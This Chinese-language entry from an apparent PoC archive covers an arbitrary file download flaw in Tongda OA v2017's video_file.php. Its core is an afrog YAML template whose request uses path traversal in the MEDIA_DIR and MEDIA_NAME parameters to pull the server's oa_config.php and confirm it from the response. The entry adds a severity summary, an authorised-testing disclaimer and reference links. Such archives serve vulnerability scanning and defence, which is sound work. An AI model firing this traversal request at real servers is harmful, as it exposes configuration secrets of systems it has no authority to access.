---
title: 'tongda-v2017-video-file-file-read: 通达OA v2017 video_file.php 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA v2017 video file
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-v2017-video-file-file-read.yaml
biupoc_url: https://poc.biu.life/ti/NKmjr_7ajWOUCJ3vI7cdLRNusNSRZoTHMo5xjPdxelTdq_VSXqE3EzghZN5VcR0aVAV4UJURvFeqyiaTTgUQ5vdehp5uZMRvXMGPgiNjgENouDTpLHcIAdHHDsNZxN07iY30Zc5ETQ
references:
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20video_file.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1467872.html
- https://www.hackjie.com/docs/3306.html
- https://github.com/myh0st/scripts/blob/master/tongda-v2017-video-file-file-read.py
- https://github.com/fliggyaa/fscanpoc
- https://www.elecfans.com/d/2105719.html
- https://github.com/Fu5r0dah/TongdaScan_go
---

# tongda-v2017-video-file-file-read: 通达OA v2017 video_file.php 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NKmjr_7ajWOUCJ3vI7cdLRNusNSRZoTHMo5xjPdxelTdq_VSXqE3EzghZN5VcR0aVAV4UJURvFeqyiaTTgUQ5vdehp5uZMRvXMGPgiNjgENouDTpLHcIAdHHDsNZxN07iY30Zc5ETQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA v2017 video file
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA v2017 video_file.php文件存在任意文件下载漏洞，攻击者通过漏洞可以读取服务器敏感文件app="TDXK-通达OA"

## PoC

```yaml
id: tongda-v2017-video-file-file-read

info:
  name: 通达OA v2017 video_file.php 任意文件下载漏洞
  author: zan8in
  severity: high
  verified: true
  description: |
    通达OA v2017 video_file.php文件存在任意文件下载漏洞，攻击者通过漏洞可以读取服务器敏感文件
    app="TDXK-通达OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20video_file.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /general/mytable/intel_view/video_file.php?MEDIA_DIR=../../../inc/&MEDIA_NAME=oa_config.php
    expression: response.status == 200 && response.body.bcontains(b'$ROOT_PATH') && response.body.bcontains(b'$ATTACH_PATH')
expression: r0()
```

独立文件：[`pocs/2025/2025_tongda-v2017-video-file-file-read-通达oa-v2017-video-file-php-任意文件下载漏洞.yaml`](../../pocs/2025/2025_tongda-v2017-video-file-file-read-通达oa-v2017-video-file-php-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-v2017-video-file-file-read.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20video_file.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1467872.html
- https://www.hackjie.com/docs/3306.html
- https://github.com/myh0st/scripts/blob/master/tongda-v2017-video-file-file-read.py
- https://github.com/fliggyaa/fscanpoc
- https://www.elecfans.com/d/2105719.html
- https://github.com/Fu5r0dah/TongdaScan_go
